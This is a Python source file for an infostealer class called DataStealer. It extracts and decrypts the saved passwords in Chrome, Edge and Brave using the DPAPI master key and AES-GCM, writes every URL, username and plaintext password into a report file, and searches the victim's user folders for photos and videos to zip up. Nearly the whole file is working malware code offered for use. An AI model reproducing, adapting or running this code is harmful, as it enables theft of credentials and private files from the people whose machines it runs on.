import os
import json
import base64
import sqlite3
import shutil
import zipfile
from datetime import datetime
import threading

# Try to import Windows-specific libraries for decryption
try:
    import win32crypt
    from Cryptodome.Cipher import AES
    HAS_CRYPTO = True
except ImportError:
    HAS_CRYPTO = False

class DataStealer:
    """Module for extracting passwords, images, and videos"""
    
    IMAGE_EXTS = ['.jpg', '.jpeg', '.png', '.gif', '.bmp', '.webp']
    VIDEO_EXTS = ['.mp4', '.mkv', '.avi', '.mov', '.wmv', '.flv']
    
    def __init__(self, config=None):
        self.config = config or {}
        self.pc_name = self.config.get("pc_name", "Unknown")
        
    def get_master_key(self, local_state_path):
        """Extract and decrypt the master key from Chrome/Edge Local State"""
        if not os.path.exists(local_state_path):
            return None
        
        try:
            with open(local_state_path, "r", encoding="utf-8") as f:
                local_state = json.load(f)
            
            encrypted_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            # Remove 'DPAPI' prefix (first 5 bytes)
            encrypted_key = encrypted_key[5:]
            # Decrypt using Windows DPAPI
            master_key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
            return master_key
        except Exception as e:
            print(f"[Stealer] Error getting master key: {e}")
            return None

    def decrypt_password(self, encrypted_password, master_key):
        """Decrypt Chrome/Edge password using AES-GCM"""
        try:
            iv = encrypted_password[3:15]
            payload = encrypted_password[15:]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            decrypted_pass = cipher.decrypt(payload)[:-16].decode() # Remove auth tag
            return decrypted_pass
        except Exception:
            # Fallback for older versions or failures
            try:
                return win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1].decode()
            except:
                return "[Decryption Failed]"

    def extract_browser_passwords(self, browser_name, profile_path):
        """Extract passwords from a specific browser profile"""
        results = []
        login_data_path = os.path.join(profile_path, "Login Data")
        local_state_path = os.path.join(os.path.dirname(profile_path), "Local State")
        
        if not os.path.exists(login_data_path):
            return results

        master_key = self.get_master_key(local_state_path)
        if not master_key and HAS_CRYPTO:
            return results

        # Copy file to avoid 'database is locked' error
        temp_db = "temp_passwords.db"
        try:
            shutil.copy2(login_data_path, temp_db)
            conn = sqlite3.connect(temp_db)
            cursor = conn.cursor()
            cursor.execute("SELECT action_url, username_value, password_value FROM logins")
            
            for url, user, enc_pass in cursor.fetchall():
                if user:
                    password = self.decrypt_password(enc_pass, master_key) if HAS_CRYPTO else "[Need pycryptodomex]"
                    results.append({
                        "browser": browser_name,
                        "url": url,
                        "user": user,
                        "pass": password
                    })
            
            conn.close()
            os.remove(temp_db)
        except Exception as e:
            print(f"[Stealer] Error extracting from {browser_name}: {e}")
            
        return results

    def get_all_passwords(self):
        """Scans multiple browsers and profiles for passwords"""
        all_creds = []
        appdata = os.getenv("LOCALAPPDATA")
        
        browsers = {
            "Chrome": os.path.join(appdata, "Google", "Chrome", "User Data"),
            "Edge": os.path.join(appdata, "Microsoft", "Edge", "User Data"),
            "Brave": os.path.join(appdata, "BraveSoftware", "Brave-Browser", "User Data")
        }
        
        for name, user_data_path in browsers.items():
            if not os.path.exists(user_data_path):
                continue
                
            # Scan for profiles (Default and Profile X)
            profiles = ["Default"]
            try:
                for item in os.listdir(user_data_path):
                    if item.startswith("Profile ") and os.path.isdir(os.path.join(user_data_path, item)):
                        profiles.append(item)
            except:
                pass
                
            for profile in profiles:
                profile_path = os.path.join(user_data_path, profile)
                if os.path.exists(os.path.join(profile_path, "Login Data")):
                    all_creds.extend(self.extract_browser_passwords(f"{name} ({profile})", profile_path))
                
        return all_creds

    def find_files(self, extensions, max_files=100):
        """Find files with specific extensions in user directories"""
        found_files = []
        user_profile = os.environ.get("USERPROFILE")
        target_dirs = ["Desktop", "Documents", "Pictures", "Downloads", "Videos"]
        
        for folder in target_dirs:
            folder_path = os.path.join(user_profile, folder)
            if not os.path.exists(folder_path):
                continue
                
            for root, dirs, files in os.walk(folder_path):
                # Skip large hidden/temp dirs
                if "AppData" in root or "node_modules" in root:
                    continue
                    
                for file in files:
                    ext = os.path.splitext(file)[1].lower()
                    if ext in extensions:
                        full_path = os.path.join(root, file)
                        size_mb = os.path.getsize(full_path) / (1024 * 1024)
                        found_files.append({
                            "name": file,
                            "path": full_path,
                            "size": f"{size_mb:.2f} MB",
                            "folder": folder
                        })
                        
                        if len(found_files) >= max_files:
                            return found_files
        return found_files

    def zip_files(self, file_paths, output_zip):
        """Zips a list of files into one archive"""
        try:
            with zipfile.ZipFile(output_zip, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for file_path in file_paths:
                    if os.path.exists(file_path):
                        # Store in zip with filename only to avoid full path disclosure
                        zipf.write(file_path, os.path.basename(file_path))
            return True
        except Exception as e:
            print(f"[Stealer] Zip error: {e}")
            return False

    def create_password_report(self):
        """Generates a text report of all passwords"""
        creds = self.get_all_passwords()
        if not creds:
            return None
            
        report_file = f"passwords_{self.pc_name}.txt"
        with open(report_file, "w", encoding="utf-8") as f:
            f.write(f"--- PASSWORD REPORT: {self.pc_name} ---\n")
            f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n")
            for c in creds:
                f.write(f"Browser: {c['browser']}\n")
                f.write(f"URL: {c['url']}\n")
                f.write(f"User: {c['user']}\n")
                f.write(f"Pass: {c['pass']}\n")
                f.write("-" * 30 + "\n")
        return report_file
